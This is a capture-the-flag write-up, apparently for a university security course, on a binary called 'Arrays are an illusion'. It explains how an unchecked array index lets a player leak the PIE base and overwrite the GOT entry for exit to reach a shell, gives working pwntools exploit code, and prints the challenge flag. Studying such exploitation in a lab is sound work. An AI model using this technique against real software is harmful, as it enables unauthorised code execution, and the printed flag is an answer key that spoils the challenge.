![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/0018f0e9-8073-4c60-9c44-b6c314478c08)

## Arrays are an illusion

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/13be44f8-ee4c-4316-bd33-44219b1f8f54)

In this program, our first input is used as an array index.  If the index is less than 0 or greater than 3, it prints the contents at that offset and allows us to overwrite it.  Since the array in questions, `songs`, is a global variable, it exists in the `.data` section.  This puts us in the perfect position for a GOT overwrite.

Any segment of memory can be accessed using the following calculation for the index:

```py
index = (0xdeadbeef - e.sym['songs']) // 8
```

We divide by 8 here since the program recognizes `songs` as an array of 8-byte character pointers.  `0xdeadbeef` can be replaced with any address in memory.

The first step in our exploit is to leak PIE.  I used `__dso_handle` as it's a pointer to itself, then wrote its own value back when prompted.

```py
p.recvuntil(b'>>>')
p.sendline(b'%i' % ((e.sym['__dso_handle'] - e.sym['songs']) // 8))
p.recvuntil(b': ')
e.address = int(p.recvline().strip(), 16) - e.sym['__dso_handle']
log.info(f"Leaked PIE base: {hex(e.address)}")
p.recvuntil(b'>>>')
p.sendline(p64(e.sym['__dso_handle']))
```

Now that we have the base for PIE, we can overwrite the GOT entry for `exit` with the address of `admin`, which will give us a shell.

```py
p.recvuntil(b'>>>')
p.sendline(b'%i' % ((e.got['exit'] - e.sym['songs']) // 8))
p.recvuntil(b'>>>')
p.sendline(p64(e.sym['admin']))
p.recvuntil(b'>>>')
```

Letting the program exit normally, we get a shell.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/6fcb3a77-3193-4f71-8ea6-a2067361a3d0)

**flag{Th1s_T3rr1ble_S1l3nc3_st0ps_m3}**
